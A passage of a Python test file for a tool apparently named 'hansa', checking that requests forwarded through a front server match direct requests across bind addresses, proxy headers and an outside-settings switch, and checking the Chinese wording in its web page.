        self.addCleanup(readings.close)
        readings.enter_context(unittest.mock.patch.object(time, "time", return_value=time.time()))
        readings.enter_context(unittest.mock.patch.object(disk, "desk_free", return_value=(3_000_000_000, 4_000_000_000)))
        readings.enter_context(unittest.mock.patch.object(memory, "measure",
                                                          return_value={"available": 1_000_000_000, "total": 2_000_000_000}))

        def get(server, path, headers):
            with contextlib.closing(http.client.HTTPConnection("127.0.0.1", server.server_port, timeout=10)) as conn:
                conn.request("GET", path, headers=headers)
                with conn.getresponse() as response:
                    return response.status, response.read(), dict(response.getheaders())

        target = start_web(self.target, "127.0.0.1", 0)
        self.addCleanup(target.server_close)
        self.addCleanup(target.shutdown)
        self.record_address("127.0.0.1", target.server_port)
        for bind in ("127.0.0.1", cli.serve_host("outside:0.0.0.0")):
            front = start_web(self.desk, bind, 0)
            try:
                origins = (False, True) if bind == "127.0.0.1" else (True,)
                for external in origins:
                    for settings_from_outside in (False, True):
                        settings = self.target.settings()
                        settings["settings_from_outside"] = settings_from_outside
                        self.assertEqual(self.target.save_settings(settings, by="page"), [])
                        direct_headers = {"Authorization": "Bearer " + self.target_key, "Accept-Encoding": "gzip"}
                        front_headers = {**self.auth, "Accept-Encoding": "gzip"}
                        if external:
                            direct_headers["X-Forwarded-Proto"] = "https"
                            if bind == "127.0.0.1":
                                front_headers["X-Forwarded-Proto"] = "https"
                        _, _, poll_headers = get(target, "/api/status", direct_headers)
                        for path, extra, expected in (("/api/status", {}, 200), ("/api/settings", {}, 200),
                                                      (picture_path, {}, 200), ("/api/missing", {}, 404),
                                                      ("/api/status", {"If-None-Match": poll_headers["ETag"]}, 304)):
                            with self.subTest(bind=bind, outside=external, switch=settings_from_outside,
                                              path=path, status=expected):
                                status, body, headers = get(target, path, {**direct_headers, **extra})
                                self.assertEqual(status, expected)
                                passed = {name: value for name, value in headers.items() if name in self.PASSED_HEADERS}
                                self.assertEqual(get(front, self.path + path, {**front_headers, **extra}),
                                                 (status, body, passed))
                                if path == "/api/settings":
                                    public = json.loads(gzip.decompress(body))
                                    self.assertIs(public["from_outside"], external)
                                    self.assertIs(public["settings"]["settings_from_outside"], settings_from_outside)
                                if path == picture_path:
                                    self.assertEqual(body, self.PNG)
                shell = get(target, "/", {})
                self.assertEqual(get(front, self.path + "/", {}), (*shell[:2], {
                    name: value for name, value in shell[2].items() if name in self.PASSED_HEADERS}))
            finally:
                front.shutdown()
                front.server_close()

    def test_forwarded_posts_match_direct_posts_for_each_origin_and_settings_switch(self):
        skip_unless_ports(self)
        from hansa import release

        def post(server, path, key, body, origin_headers):
            headers = {"Authorization": "Bearer " + key, "X-Hansa": "1", "Content-Type": "application/json",
                       "Accept": "application/json", "Accept-Encoding": "gzip", **origin_headers}
            with contextlib.closing(http.client.HTTPConnection("127.0.0.1", server.server_port, timeout=15)) as conn:
                conn.request("POST", path, json.dumps(body).encode(), headers)
                with conn.getresponse() as response:
                    passed = {name: value for name, value in response.getheaders() if name in self.PASSED_HEADERS}
                    return response.status, response.read(), passed

        def start(desk, bind, stack):
            server = start_web(desk, bind, 0)
            stack.callback(server.server_close)
            stack.callback(server.shutdown)
            return server

        def prepare(settings):
            self.assertEqual(self.target.save_settings(settings, by="page"), [])
            self.target.paused_path.unlink(missing_ok=True)
            self.target.write_key("mimo", "fixture-old-key", by="page")
            waiting = {"lane": "a", "target": "default", "state": "waiting", "commit": "a" * 40, "command": "true"}
            write_json(release.releases_file(self.target), [{**waiting, "id": 1}, {**waiting, "id": 2}])

        def state(desk):
            settings = desk.settings()
            return ([(r["state"], r.get("reason"), r.get("stop_reason")) for r in release.releases(desk)],
                    desk.paused(), settings["cool_minutes"], settings["settings_from_outside"],
                    desk.read_key("mimo") if desk.has_key("mimo") else None)

        routes = (
            ("/api/release/answer", {"id": 1, "yes": False, "reason": "Later", "commit": "a" * 40, "command": "true"}),
            ("/api/release/stop", {"id": 2, "reason": "Stopped from page"}),
            ("/api/pause", {"reason": "Paused from page"}), ("/api/resume", {}),
            ("/api/settings", None), ("/api/key", {"provider": "mimo", "key": "fixture-new-key"}),
            ("/api/alert/push-preview", {"address": "https://ntfy.sh/example", "service": "ntfy"}),
            ("/api/missing", {}),
        )
        initial = self.target.settings()
        for bind, origins in (("127.0.0.1", ("local", "proxy")), (cli.serve_host("outside:0.0.0.0"), ("wide",))):
            with contextlib.ExitStack() as servers:
                target = start(self.target, bind, servers)
                front = start(self.desk, bind, servers)
                self.record_address(bind, target.server_port)
                for origin in origins:
                    proxy = {"Forwarded": "for=192.0.2.1;proto=https"} if origin == "proxy" else {}
                    for switch in (False, True):
                        settings = {**initial, "settings_from_outside": switch}
                        self.assertEqual(self.desk.save_settings({**self.desk.settings(),
                                                                 "settings_from_outside": not switch}, by="page"), [])
                        front_state = state(self.desk)
                        direct = []
                        for server, key, prefix in ((target, self.target_key, ""), (front, self.account_key, self.path)):
                            prepare(settings)
                            for route, payload in routes:
                                with self.subTest(origin=origin, switch=switch, route=route, through_front=bool(prefix)):
                                    body = payload if payload is not None else {
                                        "settings": {**settings, "cool_minutes": 44}, "rev": self.target.settings_rev()}
                                    before = state(self.target)
                                    answer = post(server, prefix + route, key, body, proxy)
                                    after = state(self.target)
                                    changed = (origin != "wide" and (route in web.OUTSIDE_OPEN_POSTS or
                                               (route in ("/api/settings", "/api/key") and (origin == "local" or switch))))
                                    self.assertEqual(after != before, changed)
                                    if prefix:
                                        self.assertEqual((answer, after), direct.pop(0))
                                        self.assertEqual(state(self.desk), front_state)
                                    else:
                                        direct.append((answer, after))
                        self.assertEqual(direct, [])


class PageChineseWordsTest(unittest.TestCase):
    """The page's Chinese says 工作线 and the helpers' Chinese names everywhere; read from the file, no node needed."""

    PAGE = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
    CJK = re.compile(r"[一-鿿]")

    @staticmethod
    def without_interpolations(line):
        out, depth, i = [], 0, 0
        while i < len(line):
            if line.startswith("${", i):
                depth += 1
                i += 2
                continue
            if depth and line[i] == "{":
                depth += 1
            elif depth and line[i] == "}":
                depth -= 1
            elif not depth:
                out.append(line[i])
            i += 1
        return "".join(out)

    def chinese_literals(self):
        for number, line in enumerate(self.PAGE.read_text(encoding="utf-8").splitlines(), 1):
            if not self.CJK.search(line):
                continue
            for found in re.finditer(r'"((?:[^"\\]|\\.)*)"|`([^`]*)`', self.without_interpolations(line)):
                text = found.group(1) if found.group(1) is not None else found.group(2)
                if self.CJK.search(text):
                    yield number, text

    def test_chinese_sentences_say_gongzuoxian_not_lane(self):
        bare = []
        for number, text in self.chinese_literals():
            # a command, an option, a folder's name or a {placeholder} keeps its English word
            text = re.sub(r"hansa lane(?: [a-z-]+)?|--lane\b|\blanes/|\{\w+\}", "", text)
            if re.search(r"(?<![\w.-])lanes?(?!\w)", text, re.IGNORECASE):
                bare.append((number, text))
        self.assertEqual(bare, [])
        page = self.PAGE.read_text(encoding="utf-8")
        for said in ('releaseForbiddenExcept:"按工作线豁免禁词', 'forbiddenLanes:"豁免的工作线"', "项工作线豁免也会移除"):
            self.assertIn(said, page)

    def test_the_helpers_settings_say_they_hold_for_every_subagent(self):
        page = self.PAGE.read_text(encoding="utf-8")
        hints = {key: re.findall(rf'{key}:"([^"]*)"', page) for key in ("helpersModelHint", "helpersEffortHint")}
        (zh_model, en_model), (zh_effort, en_effort) = hints["helpersModelHint"], hints["helpersEffortHint"]
        for said in ("every subagent of the coordinator's session whose Agent call names no model",
                     "general-purpose, Explore or a fork", "from the next one started"):
            self.assertIn(said, en_model)
        for said in ("every subagent of the coordinator's session", "on each of its requests from the next one",
                     "also when the Agent call names another"):
            self.assertIn(said, en_effort)
        for said in ("Agent 调用没有指定模型的每个子智能体", "general-purpose、Explore", "从下一个启动的子智能体起生效"):
            self.assertIn(said, zh_model)
        for said in ("协调员会话的每个子智能体", "从它的下一次请求起生效", "Agent 调用另指定了思考强度也一样"):
            self.assertIn(said, zh_effort)
        for hint in (en_model, en_effort, zh_model, zh_effort):
            self.assertNotIn("next helper", hint)
            self.assertNotIn("下一个助手", hint)

    def test_chinese_names_the_three_helpers_one_way(self):
        page = self.PAGE.read_text(encoding="utf-8")
        for other in ("侦察员", "审阅员", "操作员"):
            self.assertFalse(other in page, other)
        hint = re.search(r'helpersModelHint:"([^"]*)"', page)[1]
        for name in ("调研助手", "复核助手", "操作助手"):
            self.assertIn(name, hint)
        for key, name in (("reviewer", "复核助手"), ("scout", "调研助手"), ("operator", "操作助手")):
            self.assertIn(f'helper_{key}:"{name}"', page)
